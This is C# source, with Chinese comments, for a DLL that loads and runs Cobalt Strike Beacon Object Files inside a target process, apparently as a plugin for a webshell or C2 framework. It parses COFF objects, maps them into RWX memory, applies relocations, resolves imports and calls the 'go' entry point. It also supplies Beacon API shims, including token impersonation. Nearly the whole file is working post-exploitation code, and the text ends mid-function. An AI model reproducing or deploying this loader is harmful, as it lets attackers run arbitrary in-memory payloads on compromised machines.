// BofLoader.dll -- 按需加载的 Beacon Object File (x64 COFF) 执行器
//
// 协议 (parameters):
//   probe=1                    环境自检（位数、版本）
//   action=bof                 执行一个 BOF：
//     bof      内联 byte[]（小文件）
//     memfile  mem:// 名称（大文件，sessionTable 里的 MemoryStream）
//     args     参数：base64 / hex / 普通字符串（自动按 CS 规则打包成单参数）
//
// 只支持 x64；在目标进程内完成 COFF 解析 -> 分配 RWX -> 重定位 -> 调 go(args,len)。
// Beacon API 用托管委托实现，输出经 BeaconOutput/BeaconPrintf 收进 result。

using System;
using System.Collections;
using System.Collections.Generic;
using System.Globalization;
using System.IO;
using System.Runtime.InteropServices;
using System.Security.Principal;
using System.Text;
using System.Threading;

namespace BofLoader
{
    public class Run
    {
        private Hashtable parameters;
        private Hashtable sessionTable;

        public override bool Equals(object obj)
        {
            if (obj != null && typeof(Hashtable).IsAssignableFrom(obj.GetType()))
            {
                parameters = (Hashtable)obj;
                try
                {
                    sessionTable = (Hashtable)parameters["sessionTable"];
                }
                catch (Exception)
                {
                    sessionTable = null;
                }
                return true;
            }
            return false;
        }

        public override int GetHashCode()
        {
            return typeof(Run).GetHashCode();
        }

        public override string ToString()
        {
            try
            {
                if (parameters == null)
                {
                    return "BofLoader: initialization parameter procedure failed";
                }
                if (parameters["probe"] != null)
                {
                    parameters["result"] = Encoding.Default.GetBytes(Probe());
                }
                else
                {
                    parameters["result"] = Encoding.Default.GetBytes(Execute());
                }
            }
            catch (Exception e)
            {
                try
                {
                    parameters["result"] = Encoding.Default.GetBytes("[!] BofLoader: " + RootMessage(e));
                }
                catch (Exception)
                {
                }
            }
            finally
            {
                parameters = null;
                sessionTable = null;
            }
            return "";
        }

        private string Probe()
        {
            StringBuilder sb = new StringBuilder();
            sb.AppendLine("[*] BofLoader 版本: " + BofLoaderImpl.Version);
            sb.AppendLine("[*] 进程位数: " + (IntPtr.Size == 8 ? "x64" : "x86"));
            sb.AppendLine("[*] BOF 支持: " + (IntPtr.Size == 8 ? "x64 COFF" : "x86 COFF"));
            return sb.ToString();
        }

        private string Execute()
        {
            byte[] bof = GetBytes("bof");
            if (bof == null || bof.Length == 0)
            {
                bof = GetMemFile("memfile", true);
            }
            if (bof == null || bof.Length == 0)
            {
                return "[!] 没有收到 BOF 字节 (bof/memfile 都为空)";
            }
            byte[] args = ParseArgs(GetString("args"));
            return BofLoaderImpl.Execute(bof, args);
        }

        private static byte[] ParseArgs(string s)
        {
            if (s == null)
            {
                return new byte[0];
            }
            s = s.Trim();
            if (s.Length == 0)
            {
                return new byte[0];
            }
            try
            {
                if (s.StartsWith("b64:", StringComparison.OrdinalIgnoreCase))
                {
                    return Convert.FromBase64String(s.Substring(4));
                }
                if (s.StartsWith("hex:", StringComparison.OrdinalIgnoreCase))
                {
                    string h = s.Substring(4);
                    byte[] outBytes = new byte[h.Length / 2];
                    for (int i = 0; i < outBytes.Length; i++)
                    {
                        outBytes[i] = Convert.ToByte(h.Substring(i * 2, 2), 16);
                    }
                    return outBytes;
                }
                if (s.StartsWith("raw:", StringComparison.OrdinalIgnoreCase))
                {
                    return Encoding.Default.GetBytes(s.Substring(4));
                }
            }
            catch (Exception)
            {
            }
            // 普通字符串：按 CS 打包规则（大端长度 + 内容）单参数打包
            byte[] data = Encoding.UTF8.GetBytes(s);
            byte[] packed = new byte[4 + data.Length];
            packed[0] = (byte)(data.Length >> 24);
            packed[1] = (byte)(data.Length >> 16);
            packed[2] = (byte)(data.Length >> 8);
            packed[3] = (byte)data.Length;
            Buffer.BlockCopy(data, 0, packed, 4, data.Length);
            return packed;
        }

        private string GetString(string key)
        {
            try
            {
                object o = parameters[key];
                if (o == null)
                {
                    return null;
                }
                return Encoding.Default.GetString((byte[])o);
            }
            catch (Exception)
            {
                return null;
            }
        }

        private byte[] GetBytes(string key)
        {
            try
            {
                return (byte[])parameters[key];
            }
            catch (Exception)
            {
                return null;
            }
        }

        private byte[] GetMemFile(string memKey, bool consume)
        {
            try
            {
                string name = GetString(memKey);
                if (name == null || sessionTable == null)
                {
                    return null;
                }
                MemoryStream ms = sessionTable[name] as MemoryStream;
                if (ms == null)
                {
                    return null;
                }
                byte[] data = ms.ToArray();
                if (consume)
                {
                    sessionTable.Remove(name);
                }
                return data;
            }
            catch (Exception)
            {
                return null;
            }
        }

        private static string RootMessage(Exception e)
        {
            Exception cur = e;
            while (cur.InnerException != null)
            {
                cur = cur.InnerException;
            }
            return cur.GetType().Name + ": " + cur.Message;
        }
    }

    // ==================================================================
    // COFF 加载器 + Beacon API 垫片
    // ==================================================================

    internal static class BofLoaderImpl
    {
        public const string Version = "0.1";

        // ---------------- 进程内执行状态 ----------------
        private static readonly object Sync = new object();
        private static readonly Dictionary<string, IntPtr> importSlots = new Dictionary<string, IntPtr>();
        private static StringBuilder output;
        private static readonly List<Delegate> keepAlive = new List<Delegate>();

        private sealed class Section
        {
            public string Name;
            public int VirtualSize;
            public int RawSize;
            public int RawPtr;
            public int RelocPtr;
            public int RelocCount;
            public int Characteristics;
            public IntPtr Base;
        }

        private sealed class Symbol
        {
            public string Name;
            public int Value;
            public short SectionNumber;
            public byte StorageClass;
            public int Index;
        }

        public static string Execute(byte[] coff, byte[] args)
        {
            lock (Sync)
            {
                output = new StringBuilder();
                try
                {
                    ExecuteInternal(coff, args);
                }
                catch (Exception e)
                {
                    output.AppendLine("[!] " + e.GetType().Name + ": " + e.Message);
                }
                return output.ToString();
            }
        }

        private static void ExecuteInternal(byte[] coff, byte[] args)
        {
            if (coff.Length < 20)
            {
                output.AppendLine("[!] COFF 太小");
                return;
            }
            int machine = ReadU16(coff, 0);
            bool is64 = machine == 0x8664;
            bool is32 = machine == 0x014c;
            if (!is64 && !is32)
            {
                output.AppendLine("[!] 未知 COFF Machine=0x" + machine.ToString("x"));
                return;
            }
            if (is64 && IntPtr.Size != 8)
            {
                output.AppendLine("[!] 这是 x64 BOF，当前是 32 位进程，无法执行（请用 x86 版 .o）");
                return;
            }
            if (is32 && IntPtr.Size != 4)
            {
                output.AppendLine("[!] 这是 x86 BOF，当前是 64 位进程，无法执行（请用 x64 版 .o）");
                return;
            }
            int numSections = ReadU16(coff, 2);
            int symPtr = ReadI32(coff, 8);
            int numSymbols = ReadI32(coff, 12);
            int optSize = ReadU16(coff, 16);
            output.AppendLine("[*] COFF: sections=" + numSections + " symbols=" + numSymbols + " opt=" + optSize);

            List<Section> sections = new List<Section>();
            int off = 20 + optSize;
            for (int i = 0; i < numSections; i++)
            {
                Section s = new Section();
                s.Name = ReadName(coff, off, symPtr, numSymbols);
                s.VirtualSize = (int)ReadU32(coff, off + 8);
                s.RawSize = (int)ReadU32(coff, off + 16);
                s.RawPtr = (int)ReadU32(coff, off + 20);
                s.RelocPtr = (int)ReadU32(coff, off + 24);
                s.RelocCount = ReadU16(coff, off + 32);
                s.Characteristics = (int)ReadU32(coff, off + 36);
                sections.Add(s);
                off += 40;
            }

            // 布局：按 16 字节对齐顺序放
            int total = 0x1000;
            for (int i = 0; i < sections.Count; i++)
            {
                total += Align(Math.Max(sections[i].RawSize, sections[i].VirtualSize), 16);
            }
            IntPtr image = VirtualAlloc(IntPtr.Zero, (uint)total, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
            if (image == IntPtr.Zero)
            {
                output.AppendLine("[!] VirtualAlloc 失败: " + Marshal.GetLastWin32Error());
                return;
            }
            output.AppendLine("[*] image @ 0x" + image.ToInt64().ToString("x") + " size=0x" + total.ToString("x"));

            long cursor = image.ToInt64() + 0x1000;
            for (int i = 0; i < sections.Count; i++)
            {
                Section s = sections[i];
                s.Base = new IntPtr(cursor);
                if (s.RawSize > 0 && s.RawPtr >= 0 && s.RawPtr + s.RawSize <= coff.Length)
                {
                    Marshal.Copy(coff, s.RawPtr, s.Base, s.RawSize);
                }
                cursor += Align(Math.Max(s.RawSize, s.VirtualSize), 16);
            }

            // 符号表
            List<Symbol> symbols = new List<Symbol>();
            Dictionary<int, int> indexToSymbol = new Dictionary<int, int>();
            int symEnd = symPtr + numSymbols * 18;
            int si = 0;
            for (int i = 0; i < numSymbols; )
            {
                int p = symPtr + i * 18;
                Symbol sym = new Symbol();
                sym.Index = i;
                byte aux = coff[p + 17];
                // 真实符号（即使带 AUX 记录）都要解析；AUX 条目本身由下面的步进跳过
                sym.Name = ReadName(coff, p, symPtr, numSymbols);
                sym.Value = (int)ReadU32(coff, p + 8);
                sym.SectionNumber = (short)ReadU16(coff, p + 12);
                sym.StorageClass = coff[p + 16];
                symbols.Add(sym);
                indexToSymbol[i] = symbols.Count - 1;
                i += 1 + aux;
            }
            output.AppendLine("[*] 解析符号: " + symbols.Count);

            // 外部符号解析缓存
            Dictionary<string, IntPtr> externals = new Dictionary<string, IntPtr>();
            Dictionary<string, IntPtr> sectionByName = new Dictionary<string, IntPtr>();
            for (int i = 0; i < sections.Count; i++)
            {
                if (!sectionByName.ContainsKey(sections[i].Name))
                {
                    sectionByName[sections[i].Name] = sections[i].Base;
                }
            }

            // 重定位
            int applied = 0, failed = 0;
            for (int i = 0; i < sections.Count; i++)
            {
                Section s = sections[i];
                for (int r = 0; r < s.RelocCount; r++)
                {
                    int rp = s.RelocPtr + r * 10;
                    int rva = (int)ReadU32(coff, rp);
                    int symIdx = (int)ReadU32(coff, rp + 4);
                    ushort type = (ushort)ReadU16(coff, rp + 8);
                    IntPtr patch = new IntPtr(s.Base.ToInt64() + rva);

                    long target;
                    int realIdx;
                    if (!indexToSymbol.TryGetValue(symIdx, out realIdx))
                    {
                        target = 0;
                    }
                    else
                    {
                        Symbol sym = symbols[realIdx];
                        if (sym.SectionNumber > 0 && sym.SectionNumber <= sections.Count)
                        {
                            target = sections[sym.SectionNumber - 1].Base.ToInt64() + sym.Value;
                        }
                        else
                        {
                            string key = sym.Name == null ? "" : sym.Name;
                            IntPtr addr;
                            if (!externals.TryGetValue(key, out addr))
                            {
                                addr = ResolveExternal(key);
                                externals[key] = addr;
                            }
                            target = addr.ToInt64();
                        }
                    }

                    // COFF 重定位公式里要带字段原有的 addend（lea 的 +4、.pdata 的偏移等）
                    if (!is64)
                    {
                        switch (type)
                        {
                            case 0x0000: // ABSOLUTE
                                applied++;
                                break;
                            case 0x0006: // DIR32
                                Marshal.WriteInt32(patch, (int)(target + Marshal.ReadInt32(patch)));
                                applied++;
                                break;
                            case 0x0007: // DIR32NB
                                Marshal.WriteInt32(patch, (int)(target + Marshal.ReadInt32(patch) - image.ToInt64()));
                                applied++;
                                break;
                            case 0x000A: // SECTION
                                {
                                    int secIdx = 0;
                                    if (symIdx >= 0 && indexToSymbol.ContainsKey(symIdx))
                                    {
                                        Symbol ss = symbols[indexToSymbol[symIdx]];
                                        secIdx = ss.SectionNumber;
                                    }
                                    Marshal.WriteInt16(patch, (short)secIdx);
                                    applied++;
                                }
                                break;
                            case 0x000B: // SECREL
                                Marshal.WriteInt32(patch, (int)(target + Marshal.ReadInt32(patch) - s.Base.ToInt64()));
                                applied++;
                                break;
                            case 0x0014: // REL32
                                {
                                    int addend = Marshal.ReadInt32(patch);
                                    Marshal.WriteInt32(patch, (int)(target + addend - (patch.ToInt64() + 4)));
                                    applied++;
                                }
                                break;
                            default:
                                failed++;
                                output.AppendLine("[!] 未支持 i386 重定位 0x" + type.ToString("x") + " in " + s.Name);
                                break;
                        }
                        continue;
                    }
                    switch (type)
                    {
                        case 0x0001: // ADDR64
                            Marshal.WriteInt64(patch, target + Marshal.ReadInt64(patch));
                            applied++;
                            break;
                        case 0x0002: // ADDR32
                            Marshal.WriteInt32(patch, (int)(target + Marshal.ReadInt32(patch)));
                            applied++;
                            break;
                        case 0x0003: // ADDR32NB
                            Marshal.WriteInt32(patch, (int)(target + Marshal.ReadInt32(patch) - image.ToInt64()));
                            applied++;
                            break;
                        case 0x0004: // REL32
                            {
                                int addend = Marshal.ReadInt32(patch);
                                Marshal.WriteInt32(patch, (int)(target + addend - (patch.ToInt64() + 4)));
                                applied++;
                            }
                            break;
                        case 0x0005:
                        case 0x0006:
                        case 0x0007:
                        case 0x0008:
                        case 0x0009:
                        case 0x000A: // REL32_1..5
                            {
                                int addend = Marshal.ReadInt32(patch);
                                Marshal.WriteInt32(patch, (int)(target + addend - (patch.ToInt64() + 4 + (type - 4))));
                                applied++;
                            }
                            break;
                        case 0x000B: // SECREL
                            {
                                int addend = Marshal.ReadInt32(patch);
                                Marshal.WriteInt32(patch, (int)(target + addend - s.Base.ToInt64()));
                                applied++;
                            }
                            break;
                        default:
                            failed++;
                            output.AppendLine("[!] 未支持重定位类型 0x" + type.ToString("x") + " in " + s.Name);
                            break;
                    }
                }
            }
            output.AppendLine("[*] 重定位: ok=" + applied + " unsupported=" + failed);

            // 找 go
            IntPtr go = IntPtr.Zero;
            for (int i = 0; i < symbols.Count; i++)
            {
                if (("go".Equals(symbols[i].Name) || "_go".Equals(symbols[i].Name)) && symbols[i].SectionNumber > 0)
                {
                    go = new IntPtr(sections[symbols[i].SectionNumber - 1].Base.ToInt64() + symbols[i].Value);
                    break;
                }
            }
            if (go == IntPtr.Zero)
            {
                for (int i = 0; i < symbols.Count; i++)
                {
                    if (("Go".Equals(symbols[i].Name) || "_Go".Equals(symbols[i].Name)) && symbols[i].SectionNumber > 0)
                    {
                        go = new IntPtr(sections[symbols[i].SectionNumber - 1].Base.ToInt64() + symbols[i].Value);
                        break;
                    }
                }
            }
            if (go == IntPtr.Zero)
            {
                output.AppendLine("[!] 找不到入口符号 go");
                return;
            }
            output.AppendLine("[*] go @ 0x" + go.ToInt64().ToString("x") + ", args=" + args.Length + " bytes");

            IntPtr pArgs = VirtualAlloc(IntPtr.Zero, (uint)Math.Max(args.Length, 1), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
            if (args.Length > 0)
            {
                Marshal.Copy(args, 0, pArgs, args.Length);
            }
            BofEntry entry = (BofEntry)Marshal.GetDelegateForFunctionPointer(go, typeof(BofEntry));
            Exception threadError = null;
            Thread th = new Thread(delegate()
            {
                try
                {
                    entry(pArgs, args.Length);
                }
                catch (Exception e)
                {
                    threadError = e;
                }
            }, 8 * 1024 * 1024);
            th.IsBackground = true;
            th.Start();
            if (!th.Join(120000))
            {
                output.AppendLine("[!] BOF 执行超时 (120s)");
            }
            if (threadError != null)
            {
                output.AppendLine("[!] BOF 异常: " + threadError.GetType().Name + ": " + threadError.Message);
            }
            VirtualFree(pArgs, 0, MEM_RELEASE);
            output.AppendLine("[*] 执行结束");
        }

        [UnmanagedFunctionPointer(CallingConvention.Cdecl)]
        private delegate void BofEntry(IntPtr args, int len);

        // ---------------- 外部符号 ----------------
        private static readonly string[] Dlls = new string[]
        {
            "kernel32.dll", "ntdll.dll", "advapi32.dll", "user32.dll", "ws2_32.dll",
            "shell32.dll", "shlwapi.dll", "ole32.dll", "oleaut32.dll", "netapi32.dll",
            "iphlpapi.dll", "psapi.dll", "bcrypt.dll", "crypt32.dll", "winhttp.dll",
            "wininet.dll", "msvcrt.dll", "ucrtbase.dll", "secur32.dll", "wtsapi32.dll",
            "mpr.dll", "dnsapi.dll", "version.dll", "credui.dll", "authz.dll"
        };

        private static IntPtr ResolveExternal(string rawName)
        {
            // __imp_X 引用的是 IAT 槽：返回“保存了真实地址的 8 字节槽”，而不是函数地址本身
            bool viaSlot = rawName.StartsWith("__imp_", StringComparison.Ordinal)
                    || rawName.StartsWith("_imp__", StringComparison.Ordinal);
            string name = rawName;
            if (viaSlot)
            {
                name = name.Substring(6);
            }
            // x86 COFF：_BeaconOutput / _KERNEL32$HeapAlloc@12 / _MSVCRT$calloc
            if (name.StartsWith("_") && !name.StartsWith("__chkstk") && !name.StartsWith("__security"))
            {
                int at = name.LastIndexOf('@');
                if (at > 0)
                {
                    int sig;
                    if (int.TryParse(name.Substring(at + 1), out sig))
                    {
                        name = name.Substring(0, at);
                    }
                }
                if (name.StartsWith("_"))
                {
                    name = name.Substring(1);
                }
            }
            IntPtr real = ResolveReal(name);
            if (!viaSlot)
            {
                return real;
            }
            lock (importSlots)
            {
                IntPtr slot;
                if (!importSlots.TryGetValue(rawName, out slot))
                {
                    slot = VirtualAlloc(IntPtr.Zero, (uint)IntPtr.Size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
                    if (slot == IntPtr.Zero)
                    {
                        output.AppendLine("[!] 分配 IAT 槽失败: " + rawName);
                        return IntPtr.Zero;
                    }
                    Marshal.WriteIntPtr(slot, 0, real);
                    importSlots[rawName] = slot;
                }
                return slot;
            }
        }

        private static IntPtr ResolveReal(string name)
        {
            if (name == "__chkstk" || name == "_chkstk" || name == "___chkstk_ms")
            {
                string[] mods = new string[] { "ntdll.dll", "msvcrt.dll", "ucrtbase.dll", "kernel32.dll" };
                string[] names = IntPtr.Size == 8
                        ? new string[] { "__chkstk", "_chkstk" }
                        : new string[] { "_chkstk", "__chkstk" };
                for (int mi = 0; mi < mods.Length; mi++)
                {
                    IntPtr h = GetModuleHandleW(mods[mi]);
                    if (h == IntPtr.Zero)
                    {
                        h = LoadLibraryW(mods[mi]);
                    }
                    if (h == IntPtr.Zero)
                    {
                        continue;
                    }
                    for (int ni = 0; ni < names.Length; ni++)
                    {
                        IntPtr p = GetProcAddress(h, names[ni]);
                        if (p != IntPtr.Zero)
                        {
                            return p;
                        }
                    }
                }
            }
            if (name == "ExitProcess")
            {
                return Marshal.GetFunctionPointerForDelegate(exitProcessThunk);
            }
            Delegate api;
            if (BeaconApi.TryGetValue(name, out api))
            {
                return Marshal.GetFunctionPointerForDelegate(api);
            }
            // TrustedSec 风格：__imp_KERNEL32$GetProcessHeap / __imp_MSVCRT$calloc
            int dollar = name.IndexOf('$');
            if (dollar > 0)
            {
                string dllName = name.Substring(0, dollar);
                string funcName = name.Substring(dollar + 1);
                if (!dllName.EndsWith(".dll", StringComparison.OrdinalIgnoreCase))
                {
                    dllName = dllName + ".dll";
                }
                IntPtr h = GetModuleHandleW(dllName);
                if (h == IntPtr.Zero)
                {
                    h = LoadLibraryW(dllName);
                }
                if (h != IntPtr.Zero)
                {
                    IntPtr p = GetProcAddress(h, funcName);
                    if (p != IntPtr.Zero)
                    {
                        return p;
                    }
                }
                output.AppendLine("[!] 未解析模块函数: " + name);
                return IntPtr.Zero;
            }
            for (int i = 0; i < Dlls.Length; i++)
            {
                IntPtr h = GetModuleHandleW(Dlls[i]);
                if (h == IntPtr.Zero)
                {
                    h = LoadLibraryW(Dlls[i]);
                }
                if (h == IntPtr.Zero)
                {
                    continue;
                }
                IntPtr p = GetProcAddress(h, name);
                if (p != IntPtr.Zero)
                {
                    return p;
                }
            }
            output.AppendLine("[!] 未解析符号: " + name);
            return IntPtr.Zero;
        }

        // ---------------- Beacon API ----------------
        private static readonly Dictionary<string, Delegate> BeaconApi = new Dictionary<string, Delegate>();

        [UnmanagedFunctionPointer(CallingConvention.Cdecl)]
        private delegate void OutputFn(int type, IntPtr data, int len);
        [UnmanagedFunctionPointer(CallingConvention.Cdecl)]
        private delegate void PrintfFn(int type, IntPtr fmt, IntPtr a1, IntPtr a2, IntPtr a3, IntPtr a4,
                IntPtr a5, IntPtr a6, IntPtr a7, IntPtr a8);
        [UnmanagedFunctionPointer(CallingConvention.Cdecl)]
        private delegate void DataParseFn(IntPtr parser, IntPtr buffer, int size);
        [UnmanagedFunctionPointer(CallingConvention.Cdecl)]
        private delegate int DataIntFn(IntPtr parser);
        [UnmanagedFunctionPointer(CallingConvention.Cdecl)]
        private delegate short DataShortFn(IntPtr parser);
        [UnmanagedFunctionPointer(CallingConvention.Cdecl)]
        private delegate IntPtr DataPtrFn(IntPtr parser, int len);
        [UnmanagedFunctionPointer(CallingConvention.Cdecl)]
        private delegate int DataLengthFn(IntPtr parser);
        [UnmanagedFunctionPointer(CallingConvention.Cdecl)]
        private delegate IntPtr DataExtractFn(IntPtr parser, IntPtr sizeOut);
        [UnmanagedFunctionPointer(CallingConvention.Cdecl)]
        private delegate void FormatAllocFn(IntPtr fmt, int max);
        [UnmanagedFunctionPointer(CallingConvention.Cdecl)]
        private delegate void FormatResetFn(IntPtr fmt);
        [UnmanagedFunctionPointer(CallingConvention.Cdecl)]
        private delegate void FormatFreeFn(IntPtr fmt);
        [UnmanagedFunctionPointer(CallingConvention.Cdecl)]
        private delegate void FormatAppendFn(IntPtr fmt, IntPtr data, int len);
        [UnmanagedFunctionPointer(CallingConvention.Cdecl)]
        private delegate void FormatIntFn(IntPtr fmt, int value);
        [UnmanagedFunctionPointer(CallingConvention.Cdecl)]
        private delegate void FormatPrintfFn(IntPtr fmt, IntPtr fmtString, IntPtr a1, IntPtr a2, IntPtr a3,
                IntPtr a4, IntPtr a5, IntPtr a6, IntPtr a7, IntPtr a8);
        [UnmanagedFunctionPointer(CallingConvention.Cdecl)]
        private delegate IntPtr FormatToStringFn(IntPtr fmt, IntPtr sizeOut);
        [UnmanagedFunctionPointer(CallingConvention.Cdecl)]
        private delegate int IsAdminFn();
        [UnmanagedFunctionPointer(CallingConvention.Cdecl)]
        private delegate bool UseTokenFn(IntPtr token);
        [UnmanagedFunctionPointer(CallingConvention.Cdecl)]
        private delegate void RevertTokenFn();
        [UnmanagedFunctionPointer(CallingConvention.Cdecl)]
        private delegate IntPtr VirtualAllocFn(IntPtr addr, uint size, uint type, uint protect);
        [UnmanagedFunctionPointer(CallingConvention.Cdecl)]
        private delegate bool VirtualProtectFn(IntPtr addr, uint size, uint newProtect, IntPtr oldProtect);
        [UnmanagedFunctionPointer(CallingConvention.Cdecl)]
        private delegate bool VirtualFreeFn(IntPtr addr, uint size, uint freeType);

        private static readonly OutputFn fOutput = BeaconOutput;
        private static readonly PrintfFn fPrintf = BeaconPrintf;
        private static readonly DataParseFn fDataParse = BeaconDataParse;
        private static readonly DataIntFn fDataInt = BeaconDataInt;
        private static readonly DataShortFn fDataShort = BeaconDataShort;
        private static readonly DataPtrFn fDataPtr = BeaconDataPtr;
        private static readonly DataLengthFn fDataLength = BeaconDataLength;
        private static readonly DataExtractFn fDataExtract = BeaconDataExtract;
        private static readonly FormatAllocFn fFormatAlloc = BeaconFormatAlloc;
        private static readonly FormatResetFn fFormatReset = BeaconFormatReset;
        private static readonly FormatFreeFn fFormatFree = BeaconFormatFree;
        private static readonly FormatAppendFn fFormatAppend = BeaconFormatAppend;
        private static readonly FormatIntFn fFormatInt = BeaconFormatInt;
        private static readonly FormatPrintfFn fFormatPrintf = BeaconFormatPrintf;
        private static readonly FormatToStringFn fFormatToString = BeaconFormatToString;
        private static readonly IsAdminFn fIsAdmin = BeaconIsAdmin;
        private static readonly UseTokenFn fUseToken = BeaconUseToken;
        private static readonly RevertTokenFn fRevertToken = BeaconRevertToken;
        private static readonly VirtualAllocFn fVirtualAlloc = BeaconVirtualAlloc;
        private static readonly VirtualProtectFn fVirtualProtect = BeaconVirtualProtect;
        private static readonly VirtualFreeFn fVirtualFree = BeaconVirtualFree;

        static BofLoaderImpl()
        {
            BeaconApi["BeaconOutput"] = fOutput;
            BeaconApi["BeaconPrintf"] = fPrintf;
            BeaconApi["BeaconDataParse"] = fDataParse;
            BeaconApi["BeaconDataInt"] = fDataInt;
            BeaconApi["BeaconDataShort"] = fDataShort;
            BeaconApi["BeaconDataPtr"] = fDataPtr;
            BeaconApi["BeaconDataLength"] = fDataLength;
            BeaconApi["BeaconDataExtract"] = fDataExtract;
            BeaconApi["BeaconFormatAlloc"] = fFormatAlloc;
            BeaconApi["BeaconFormatReset"] = fFormatReset;
            BeaconApi["BeaconFormatFree"] = fFormatFree;
            BeaconApi["BeaconFormatAppend"] = fFormatAppend;
            BeaconApi["BeaconFormatInt"] = fFormatInt;
            BeaconApi["BeaconFormatPrintf"] = fFormatPrintf;
            BeaconApi["BeaconFormatToString"] = fFormatToString;
            BeaconApi["BeaconIsAdmin"] = fIsAdmin;
            BeaconApi["BeaconUseToken"] = fUseToken;
            BeaconApi["BeaconRevertToken"] = fRevertToken;
            BeaconApi["BeaconVirtualAlloc"] = fVirtualAlloc;
            BeaconApi["BeaconVirtualProtect"] = fVirtualProtect;
            BeaconApi["BeaconVirtualFree"] = fVirtualFree;
            keepAlive.Add(fOutput);
            keepAlive.Add(fPrintf);
            keepAlive.Add(fDataParse);
            keepAlive.Add(fDataInt);
            keepAlive.Add(fDataShort);
            keepAlive.Add(fDataPtr);
            keepAlive.Add(fDataLength);
            keepAlive.Add(fDataExtract);
            keepAlive.Add(fFormatAlloc);
            keepAlive.Add(fFormatReset);
            keepAlive.Add(fFormatFree);
            keepAlive.Add(fFormatAppend);
            keepAlive.Add(fFormatInt);
            keepAlive.Add(fFormatPrintf);
            keepAlive.Add(fFormatToString);
            keepAlive.Add(fIsAdmin);
            keepAlive.Add(fUseToken);
            keepAlive.Add(fRevertToken);
            keepAlive.Add(fVirtualAlloc);
            keepAlive.Add(fVirtualProtect);
            keepAlive.Add(fVirtualFree);
            keepAlive.Add(exitProcessThunk);
        }

        private static void BeaconOutput(int type, IntPtr data, int len)
        {
            if (data == IntPtr.Zero || len <= 0)
            {
                return;
            }
            byte[] buf = new byte[len];
            Marshal.Copy(data, buf, 0, len);
            output.Append(Encoding.Default.GetString(buf));
            if (output.Length > 0 && output[output.Length - 1] != '\n')
            {
                output.AppendLine();
            }
        }

        private static void BeaconPrintf(int type, IntPtr fmt, IntPtr a1, IntPtr a2, IntPtr a3, IntPtr a4,
                IntPtr a5, IntPtr a6, IntPtr a7, IntPtr a8)
        {
            if (fmt == IntPtr.Zero)
            {
                return;
            }
            string f = Marshal.PtrToStringAnsi(fmt);
            IntPtr[] args = new IntPtr[] { a1, a2, a3, a4, a5, a6, a7, a8 };
            output.Append(Format(f, args));
        }

        // ---------------- 参数/格式结构 ----------------
        // datap / format 都是 { void* original; void* buffer; int length; int size; } (24 bytes)
        private static IntPtr PtrAt(IntPtr p, int off) { return Marshal.ReadIntPtr(p, off); }
        private static void SetPtr(IntPtr p, int off, IntPtr v) { Marshal.WriteIntPtr(p, off, v); }
        private static int IntAt(IntPtr p, int off) { return Marshal.ReadInt32(p, off); }
        private static void SetInt(IntPtr p, int off, int v) { Marshal.WriteInt32(p, off, v); }

        private static void BeaconDataParse(IntPtr parser, IntPtr buffer, int size)
        {
            SetPtr(parser, 0, buffer);
            SetPtr(parser, 8, buffer);
            SetInt(parser, 16, size);
            SetInt(parser, 20, size);
        }

        private static int BeaconDataInt(IntPtr parser)
        {
            int len = IntAt(parser, 16);
            if (len < 4)
            {
                return 0;
            }
            IntPtr p = PtrAt(parser, 8);
            int v = (Marshal.ReadByte(p, 0) << 24) | (Marshal.ReadByte(p, 1) << 16)
                    | (Marshal.ReadByte(p, 2) << 8) | Marshal.ReadByte(p, 3);
            SetPtr(parser, 8, new IntPtr(p.ToInt64() + 4));
            SetInt(parser, 16, len - 4);
            return v;
        }

        private static short BeaconDataShort(IntPtr parser)
        {
            int len = IntAt(parser, 16);
            if (len < 2)
            {
                return 0;
            }
            IntPtr p = PtrAt(parser, 8);
            short v = (short)((Marshal.ReadByte(p, 0) << 8) | Marshal.ReadByte(p, 1));
            SetPtr(parser, 8, new IntPtr(p.ToInt64() + 2));
            SetInt(parser, 16, len - 2);
            return v;
        }

        private static IntPtr BeaconDataPtr(IntPtr parser, int len)
        {
            if (len <= 0 || IntAt(parser, 16) < len)
            {
                return IntPtr.Zero;
            }
            IntPtr p = PtrAt(parser, 8);
            SetPtr(parser, 8, new IntPtr(p.ToInt64() + len));
            SetInt(parser, 16, IntAt(parser, 16) - len);
            return p;
        }

        private static int BeaconDataLength(IntPtr parser)
        {
            return IntAt(parser, 16);
        }

        private static IntPtr BeaconDataExtract(IntPtr parser, IntPtr sizeOut)
        {
            int len = BeaconDataInt(parser);
            IntPtr p = PtrAt(parser, 8);
            if (len < 0 || len > IntAt(parser, 16))
            {
                if (sizeOut != IntPtr.Zero)
                {
                    Marshal.WriteInt32(sizeOut, 0);
                }
                return IntPtr.Zero;
            }
            // 与 CS 一致：len=0 时返回当前缓冲区指针（不为 NULL），只写 size=0
            SetPtr(parser, 8, new IntPtr(p.ToInt64() + len));
            SetInt(parser, 16, IntAt(parser, 16) - len);
            if (sizeOut != IntPtr.Zero)
            {
                Marshal.WriteInt32(sizeOut, len);
            }
            return p;
        }

        private static void BeaconFormatAlloc(IntPtr fmt, int max)
        {
            if (max <= 0)
            {
                max = 1;
            }
            IntPtr buf = VirtualAlloc(IntPtr.Zero, (uint)max, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
            SetPtr(fmt, 0, buf);
            SetPtr(fmt, 8, buf);
            SetInt(fmt, 16, 0);
            SetInt(fmt, 20, max);
        }

        private static void BeaconFormatReset(IntPtr fmt)
        {
            SetPtr(fmt, 8, PtrAt(fmt, 0));
            SetInt(fmt, 16, 0);
        }

        private static void BeaconFormatFree(IntPtr fmt)
        {
            IntPtr buf = PtrAt(fmt, 0);
            if (buf != IntPtr.Zero)
            {
                VirtualFree(buf, 0, MEM_RELEASE);
            }
            SetPtr(fmt, 0, IntPtr.Zero);
            SetPtr(fmt, 8, IntPtr.Zero);
            SetInt(fmt, 16, 0);
            SetInt(fmt, 20, 0);
        }

        private static void BeaconFormatAppend(IntPtr fmt, IntPtr data, int len)
        {
            if (data == IntPtr.Zero || len <= 0)
            {
                return;
            }
            int used = IntAt(fmt, 16);
            int cap = IntAt(fmt, 20);
            if (used + len > cap)
            {
                return;
            }
            byte[] tmp = new byte[len];
            Marshal.Copy(data, tmp, 0, len);
            Marshal.Copy(tmp, 0, new IntPtr(PtrAt(fmt, 0).ToInt64() + used), len);
            SetInt(fmt, 16, used + len);
        }

        private static void BeaconFormatInt(IntPtr fmt, int value)
        {
            int used = IntAt(fmt, 16);
            int cap = IntAt(fmt, 20);
            if (used + 4 > cap)
            {
